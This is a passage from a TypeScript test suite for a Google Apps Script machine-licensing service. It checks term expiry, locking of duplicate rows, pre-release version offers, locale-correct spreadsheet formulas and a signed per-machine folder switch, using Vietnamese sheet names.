    s.row('CC-0000-0000-0001')![c - 1] = '30 ngày';
    const r0 = sh.rows.indexOf(s.row(machine)!) + 1;
    (s.sandbox.onEdit as (e: unknown) => void)({
      range: { getSheet: () => sh, getRow: () => r0, getColumn: () => c, getNumRows: () => 2, getNumColumns: () => 1, getA1Notation: () => 'O2:O3' },
    });
    assert.ok(String(s.row(machine)![col(s, 'Hết hạn')]).length > 0);
    assert.ok(String(s.row('CC-0000-0000-0001')![col(s, 'Hết hạn')]).length > 0);
    pick(s, 'Ngày bắt đầu', text(new Date(Date.now() - 10 * DAY)));
    s.row(machine)![col(s, 'Trạng thái')] = 'Disabled';
    assert.match(s.get({ action: 'status', machine }).status, /\|disabled\|/);
  });

  it('colours, Tổng quan and the weekly email know about terms', () => {
    const s = setup();
    setup(s, 'CC-0000-0000-0001');
    pick(s, 'Thời hạn', '7 ngày');
    pick(s, 'Ngày bắt đầu', text(new Date(Date.now() - 5 * DAY)));
    pick(s, 'Thời hạn', '3 ngày', 'CC-0000-0000-0001');
    pick(s, 'Ngày bắt đầu', text(new Date(Date.now() - 9 * DAY)), 'CC-0000-0000-0001');
    const rules = s.sheet()!.cfRules.map(r => String((r as { getBooleanCondition(): { getCriteriaValues(): unknown[] } }).getBooleanCondition().getCriteriaValues()[0]));
    assert.ok(rules.some(f => /="Hết hạn"\)$/.test(f)) && rules.some(f => /ISNUMBER\(\$\w+2\),\$\w+2<=3\)$/.test(f)));
    assert.ok([...s.sheets.get('Tổng quan')!.formulas.values()].some(f => f.includes('="Hết hạn")+(IFERROR(')));
    (s.sandbox.guiEmailHangTuan as () => void)();
    const body = s.mails.at(-1)!.body;
    assert.match(body, /Sắp hết thời hạn \(≤ 7 ngày\) \(1\):\n {2}- CC-1A2B-3C4D-5E6F — PC \(u\), còn 2 ngày/);
    assert.match(body, /Đã hết thời hạn \(máy bị khóa tới khi gia hạn\) \(1\):\n {2}- CC-0000-0000-0001/);
  });
});

describe('a machine with several rows (Apps Script)', () => {
  it('a Disabled on any of its rows locks it, the duplicate is logged once', () => {
    const s = loadService();
    const machine = 'CC-1A2B-3C4D-5E6F';
    (s.sandbox.caiDat as () => void)();
    s.get({ action: 'request', machine, device: 'PC', user: 'u' });
    const sh = s.sheet()!;
    const st = (sh.rows[0] as string[]).indexOf('Trạng thái');
    s.row(machine)![st] = 'Active';
    const copy = [...s.row(machine)!];
    copy[st] = 'Disabled';
    sh.rows.push(copy); // the owner copied the row and disabled the copy
    assert.match(s.get({ action: 'status', machine }).status, /\|disabled\|/);
    assert.equal(s.get({ action: 'status', machine }).license, undefined);
    const key = (s.sandbox.makeKey as (m: string) => string)(machine);
    assert.equal(s.get({ action: 'activate', machine, key }).ok, false);
    assert.equal(s.get({ action: 'request', machine, device: 'PC', user: 'u' }).ok, false);
    assert.equal(s.sheets.get('Nhật ký')!.rows.filter(x => x[2] === 'Mã máy có nhiều dòng').length, 1);
    copy[st] = 'Active';
    assert.match(s.get({ action: 'status', machine }).status, /\|active\|/);
  });
});

describe('test releases (Pre-release) and "Bản mới nhất" (Apps Script, docs/ke-hoach-kenh-thu.md)', () => {
  const machine = 'CC-1A2B-3C4D-5E6F';
  const col = (s: ReturnType<typeof loadService>, header: string) => (s.sheet()!.rows[0] as string[]).indexOf(header);
  const update = (s: ReturnType<typeof loadService>, ver: string) => {
    const n = s.get({ action: 'status', machine, ver, nt: '1' }).notice.split('|');
    return JSON.parse(Buffer.from(n[3], 'base64url').toString('utf8')).update;
  };
  const setup = () => {
    const s = loadService();
    s.feed.text = releasesFeed(['0.9.14', '0.9.13', '0.9.12']); // 0.9.14 is a Pre-release: in the feed, not latest
    s.feed.latest = '0.9.13';
    (s.sandbox.caiDat as () => void)();
    s.get({ action: 'request', machine, device: 'PC', user: 'u' });
    s.row(machine)![col(s, 'Trạng thái')] = 'Active';
    return s;
  };

  it('B4 is the release marked latest; the test release is listed and marked, never offered below the minimum', () => {
    const s = setup();
    assert.equal(s.sheets.get('Tổng quan')!.rows[3][1], '0.9.13');
    const vs = s.sheets.get('Phiên bản')!;
    assert.deepEqual(vs.rows.slice(1, 4).map(r => [r[0], r[1]]), [['0.9.14', 'bản thử (chưa phát hành rộng)'], ['0.9.13', ''], ['0.9.12', '']]);
    s.sheets.get('Tổng quan')!.rows[2][1] = '0.9.13'; // minimum
    s.cache.delete('vinfo');
    assert.deepEqual(update(s, '0.9.12'), { version: '0.9.13', min: '0.9.13' }, 'the latest release, not the test one');
    // the owner picks the test release for this machine: then it is offered
    s.row(machine)![col(s, 'Cập nhật lên bản')] = '0.9.14';
    assert.deepEqual(update(s, '0.9.13'), { version: '0.9.14' });
    assert.deepEqual(update(s, '0.9.12'), { version: '0.9.14', min: '0.9.13' });
  });

  it('latest.json unreachable: B4 keeps the last known release (a test release never lands there)', () => {
    const s = setup();
    s.feed.text = releasesFeed(['0.9.15', '0.9.14', '0.9.13']);
    s.feed.latestCode = 404;
    (s.sandbox.refreshVersions as (f: boolean) => void)(true);
    assert.equal(s.sheets.get('Tổng quan')!.rows[3][1], '0.9.13');
    assert.equal(s.sheets.get('Phiên bản')!.rows[1][1], 'bản thử (chưa phát hành rộng)', '0.9.15 is above the last known latest');
  });

  it('released widely ("mở rộng"): the mark goes away, B4 follows; the owner\'s own notes stay with their version', () => {
    const s = setup();
    const vs = s.sheets.get('Phiên bản')!;
    vs.rows[3][1] = 'bản ổn định cho khách A'; // the owner's note on 0.9.12
    s.feed.latest = '0.9.14';
    s.feed.text = releasesFeed(['0.9.15', '0.9.14', '0.9.13', '0.9.12']);
    (s.sandbox.refreshVersions as (f: boolean) => void)(true);
    assert.equal(s.sheets.get('Tổng quan')!.rows[3][1], '0.9.14');
    assert.deepEqual(vs.rows.slice(1, 5).map(r => [r[0], r[1]]),
      [['0.9.15', 'bản thử (chưa phát hành rộng)'], ['0.9.14', ''], ['0.9.13', ''], ['0.9.12', 'bản ổn định cho khách A']]);
  });
});

describe('formulas in the spreadsheet locale (Apps Script, 04/12/2026: #ERROR! in a vi_VN sheet)', () => {
  const machine = 'CC-1A2B-3C4D-5E6F';
  const col = (s: ReturnType<typeof loadService>, header: string) => (s.sheet()!.rows[0] as string[]).indexOf(header);
  const caiDat = (s: ReturnType<typeof loadService>) => (s.sandbox.caiDat as () => void)();
  const fx = (s: ReturnType<typeof loadService>, f: string) => (s.sandbox.fx as (f: string) => string)(f);
  const cfFormulas = (s: ReturnType<typeof loadService>) =>
    s.sheet()!.cfRules.map(r => String((r as { getBooleanCondition(): { getCriteriaValues(): unknown[] } }).getBooleanCondition().getCriteriaValues()[0]));
  const pickTerm = (s: ReturnType<typeof loadService>, value: string) => {
    const sh = s.sheet()!;
    const row = sh.rows.indexOf(s.row(machine)!) + 1;
    const c = col(s, 'Thời hạn') + 1;
    s.row(machine)![c - 1] = value;
    (s.sandbox.onEdit as (e: unknown) => void)({
      value, range: { getSheet: () => sh, getRow: () => row, getColumn: () => c, getNumRows: () => 1, getNumColumns: () => 1, getA1Notation: () => 'X' },
    });
  };

  it('vi_VN: Tổng quan, Còn lại and the colours are written with ";" and "\\", text kept, nothing shows #ERROR!', () => {
    const s = loadService({ locale: 'vi' });
    caiDat(s);
    s.get({ action: 'request', machine, device: 'PC', user: 'u' });
    s.row(machine)![col(s, 'Trạng thái')] = 'Active';
    pickTerm(s, '7 ngày');
    const ov = s.sheets.get('Tổng quan')!;
    assert.equal(ov.rows[6][1], `=COUNTIF('Thiết bị'!F2:F;"Chờ duyệt")`);
    assert.equal(ov.rows[9][1], `=COUNTA('Thiết bị'!A2:A)`);
    const all = [...ov.formulas.entries()].filter(([k]) => k !== '1,26').map(([, f]) => f);
    assert.ok(all.length >= 8);
    for (const f of all) assert.equal(formulaValue(f, s.env), f, 'parses in vi_VN: ' + f);
    const query = all.find(f => f.includes('QUERY('))!;
    assert.ok(query.includes("\"select Col1, count(Col1) where Col1 <> '' group by Col1 label Col1 'Phiên bản', count(Col1) 'Số máy'\";0)"), query);
    assert.ok(all.some(f => f.includes("FILTER({'Thiết bị'!A2:A\\'Thiết bị'!B2:B\\'Thiết bị'!H2:H};")), 'array columns with \\');
    const left = String(s.row(machine)![col(s, 'Còn lại (ngày)')]);
    assert.match(left, /^=IF\(\w+\d+="";"";IFERROR\(IF\(DATE\(VALUE\(MID\(/);
    assert.notEqual(left, '#ERROR!');
    for (const f of cfFormulas(s)) assert.equal(formulaValue(f, s.env), f, 'colour rule parses: ' + f);
    assert.equal(ov.rows[0][25], '', 'the probe cell Z1 is cleared');
  });

  it('en_US: formulas stay exactly as before (",")', () => {
    const s = loadService();
    caiDat(s);
    const ov = s.sheets.get('Tổng quan')!;
    assert.equal(ov.rows[6][1], `=COUNTIF('Thiết bị'!F2:F,"Chờ duyệt")`);
    assert.ok(cfFormulas(s).every(f => f.includes(',') && !f.includes(';')));
    assert.equal(fx(s, '=IF(A1,1.5,{1,2})'), '=IF(A1,1.5,{1,2})');
  });

  it('fx: only separators outside text and sheet names change; nested calls inside arrays; decimals', () => {
    const s = loadService({ locale: 'vi' });
    caiDat(s);
    assert.equal(fx(s, '=IF(A1,1.5,{1,2})'), '=IF(A1;1,5;{1\\2})');
    assert.equal(fx(s, `=FILTER({IF(A2:A,1,2),'a, b'!B2:B},"x, ""y""",C2:C<>"")`), `=FILTER({IF(A2:A;1;2)\\'a, b'!B2:B};"x, ""y""";C2:C<>"")`);
    assert.equal(fx(s, '=COUNTA(A2:A)'), '=COUNTA(A2:A)');
  });

  it('a "Còn lại" written the en_US way (#ERROR!) is written again by caiDat; a locale change is followed', () => {
    const s = loadService({ locale: 'vi' });
    caiDat(s);
    s.get({ action: 'request', machine, device: 'PC', user: 'u' });
    s.row(machine)![col(s, 'Trạng thái')] = 'Active';
    pickTerm(s, '30 ngày');
    s.row(machine)![col(s, 'Còn lại (ngày)')] = '#ERROR!'; // what the older server left in a vi_VN sheet
    caiDat(s);
    assert.match(String(s.row(machine)![col(s, 'Còn lại (ngày)')]), /^=IF\(\w+\d+="";""/);
    s.env.locale = 'en'; // the owner switched the sheet to Hoa Kỳ: caiDat looks again
    caiDat(s);
    assert.equal(s.sheets.get('Tổng quan')!.rows[6][1], `=COUNTIF('Thiết bị'!F2:F,"Chờ duyệt")`);
  });

  it('kiemTra stops on a formula error in Tổng quan and logs B4 + the last GitHub read', () => {
    const ok = loadService({ locale: 'vi' });
    ok.feed.latest = '0.9.8';
    (ok.sandbox.kiemTra as () => void)();
    const line = ok.logs.find(l => l.startsWith('Bản mới nhất'))!;
    assert.match(line, /^Bản mới nhất \(Tổng quan B4\): 0\.9\.8 — lần đọc GitHub gần nhất: .+: đọc được 0\.9\.8 — dấu ngăn công thức: ";"$/);
    const broken = loadService({ locale: 'vi' });
    broken.env.probeBroken = true; // the probe cannot tell: formulas written with "," in a vi_VN sheet
    assert.throws(() => (broken.sandbox.kiemTra as () => void)(), /ô B7 trang "Tổng quan" báo #ERROR!/);
    const down = loadService();
    down.feed.latestCode = 404;
    caiDat(down);
    assert.match(down.props.get('latestRead')!, /: lỗi HTTP 404$/);
  });
});

describe('"Thư mục làm việc" switch per machine (Apps Script, CCF1)', () => {
  const machine = 'CC-1A2B-3C4D-5E6F';
  const col = (s: ReturnType<typeof loadService>, header: string) => (s.sheet()!.rows[0] as string[]).indexOf(header);
  const setup = (opts: { locale?: 'en' | 'vi' } = {}, m = machine) => {
    const s = loadService(opts);
    (s.sandbox.caiDat as () => void)();
    s.get({ action: 'request', machine: m, device: 'PC-AN', user: 'u' });
    s.row(m)![col(s, 'Trạng thái')] = 'Active';
    return s;
  };
  const fsheet = (s: ReturnType<typeof loadService>) => s.sheets.get('Thư mục làm việc')!;
  const frow = (s: ReturnType<typeof loadService>, m = machine) => fsheet(s).rows.find(r => r[0] === m)!;
  const folder = (s: ReturnType<typeof loadService>, m = machine, extra: Record<string, string> = { fd: '1' }) =>
    s.get({ action: 'status', machine: m, ver: '0.9.16', ...extra }).folder as string | undefined;
  const parts = (line: string) => { const p = line.split('|'); assert.equal(p.length, 5); assert.equal(p[0], 'CCF1'); return p; };
  const setOnOff = (s: ReturnType<typeof loadService>, value: unknown, m = machine) => { frow(s, m)[3] = value; };

  it('has its own sheet (Thiết bị gets no new column), one row per machine, default Tắt, Thiết bị / Phiên bản by formula', () => {
    const s = setup();
    const f = fsheet(s);
    assert.deepEqual(f.rows[0], ['Mã máy', 'Thiết bị', 'Phiên bản', 'Bật / Tắt']);
    assert.equal(f.rows.length, 2);
    assert.equal(frow(s)[3], 'Tắt');
    assert.match(String(f.formulas.get('2,2')), /^=IFERROR\(INDEX\('Thiết bị'!B:B,MATCH\(\$A2,'Thiết bị'!A:A,0\)\),""\)$/);
    assert.match(String(f.formulas.get('2,3')), /^=IFERROR\(INDEX\('Thiết bị'!H:H,MATCH\(\$A2,'Thiết bị'!A:A,0\)\),""\)$/);
    assert.ok(!(s.sheet()!.rows[0] as string[]).some(h => /thư mục/i.test(h)), 'no folder column on Thiết bị');
    (s.sandbox.caiDat as () => void)(); // idempotent
    assert.equal(fsheet(s).rows.length, 2);
  });

  it('every machine of Thiết bị gets a row: new requests and machines that were there before the sheet existed', () => {
    const s = setup();
    s.get({ action: 'request', machine: 'CC-0000-0000-0001', device: 'PC2', user: 'v' });
    assert.ok(frow(s, 'CC-0000-0000-0001'));
    assert.equal(frow(s, 'CC-0000-0000-0001')[3], 'Tắt');
    s.sheet()!.rows.push(['CC-0000-0000-0002', 'PC3', 'w', '', '', 'Active']); // added by hand
    (s.sandbox.caiDat as () => void)();
    assert.equal(frow(s, 'CC-0000-0000-0002')[3], 'Tắt');
    assert.equal(fsheet(s).rows.length, 4);
  });

  it('vi_VN: the lookup formulas are written with ";"', () => {
    const s = setup({ locale: 'vi' });
    assert.equal(fsheet(s).formulas.get('2,2'), `=IFERROR(INDEX('Thiết bị'!B:B;MATCH($A2;'Thiết bị'!A:A;0));"")`);
    assert.notEqual(frow(s)[1], '#ERROR!');
  });

  it('default off: a signed CCF1 with 0, only when the plugin asks (fd=1), valid signature for this machine', () => {
    const s = setup();
    const line = folder(s)!;
    assert.ok(line, 'answer carries folder');
    assert.ok(verify(line, s.publicKey));
    const p = parts(line);
    assert.equal(p[1], machine);
    assert.match(p[2], /^\d{14}$/);
    assert.equal(p[3], '0');
    // an older plugin does not ask: nothing is sent (also not with only tm / nt)
    assert.equal(folder(s, machine, {}), undefined);
    assert.equal(folder(s, machine, { tm: '1', nt: '1' }), undefined);
  });

  it('Bật turns it on (1); empty, typos and unknown values stay off; the switch changes the next answer', () => {
    const s = setup();
    setOnOff(s, 'Bật');
    assert.equal(parts(folder(s)!)[3], '1');
    assert.ok(verify(folder(s)!, s.publicKey));
    setOnOff(s, '  bật ');
    assert.equal(parts(folder(s)!)[3], '1', 'case and spaces do not matter');
    for (const v of ['', 'Tắt', 'tat', 'on', 'true', '1', 'Bat', 'Bật?', 'Bật luôn']) {
      setOnOff(s, v);
      assert.equal(parts(folder(s)!)[3], '0', `"${v}" is off`);
    }
  });

  it('a machine without a row, a locked machine and a machine that is not Active are off', () => {
    const s = setup();
    setOnOff(s, 'Bật');
    // no row on the folder sheet
    fsheet(s).rows.splice(fsheet(s).rows.indexOf(frow(s)), 1);
    assert.equal(parts(folder(s)!)[3], '0');
    // row back, but the machine is Disabled / Chờ duyệt: the answer is 0 whatever the cell says
    fsheet(s).rows.push([machine, '', '', 'Bật']);
    assert.equal(parts(folder(s)!)[3], '1');
    s.row(machine)![col(s, 'Trạng thái')] = 'Disabled';
    assert.equal(parts(folder(s)!)[3], '0');
    s.row(machine)![col(s, 'Trạng thái')] = 'Chờ duyệt';
    assert.equal(parts(folder(s)!)[3], '0');
    // a machine the owner never saw
    assert.equal(parts(folder(s, 'CC-9999-9999-9999')!)[3], '0');
  });

  it('two rows of one machine: every row must say Bật', () => {
    const s = setup();
    setOnOff(s, 'Bật');
    fsheet(s).rows.push([machine, '', '', 'Tắt']);
    assert.equal(parts(folder(s)!)[3], '0');
    fsheet(s).rows[fsheet(s).rows.length - 1][3] = 'Bật';
    assert.equal(parts(folder(s)!)[3], '1');
  });

  it('onEdit on the folder sheet logs Bật / Tắt old → new (and only column D)', () => {
    const s = setup();
    const f = fsheet(s);
    const edit = (c: number, oldValue: unknown, value: unknown) => (s.sandbox.onEdit as (e: unknown) => void)({
      oldValue, value, range: { getSheet: () => f, getRow: () => 2, getColumn: () => c, getNumRows: () => 1, getNumColumns: () => 1, getA1Notation: () => 'D2' },
    });
    edit(4, 'Tắt', 'Bật');
    const log = s.sheets.get('Nhật ký')!.rows;
    assert.ok(log.some(r => r[1] === machine && r[2] === 'Sửa Thư mục làm việc' && r[3] === 'Tắt → Bật'));
    const n = log.length;
    edit(2, 'x', 'y'); // the Thiết bị column is a formula: not logged
    assert.equal(log.length, n);
    (s.sandbox.onEdit as (e: unknown) => void)({
      range: { getSheet: () => f, getRow: () => 2, getColumn: () => 4, getNumRows: () => 3, getNumColumns: () => 1, getA1Notation: () => 'D2:D4' },
    });
    assert.ok(log.some(r => r[2] === 'Sửa nhiều ô' && String(r[3]).includes('Thư mục làm việc')));
  });

  it('kiemTra builds the sheet, checks default off / on and leaves the test machine off', () => {
    const s = loadService();
    (s.sandbox.kiemTra as () => void)();
    assert.equal(frow(s, 'CC-1234-5678-9ABC')[3], 'Tắt');
    assert.equal(parts(folder(s, 'CC-1234-5678-9ABC')!)[3], '0');
    // a broken switch is reported
    const s2 = loadService();
    (s2.sandbox.kiemTra as () => void)();
    s2.sheets.delete('Thư mục làm việc');
    (s2.sandbox.kiemTra as () => void)(); // caiDat inside kiemTra rebuilds the sheet and the test machine row
    assert.equal(frow(s2, 'CC-1234-5678-9ABC')[3], 'Tắt');
  });
});
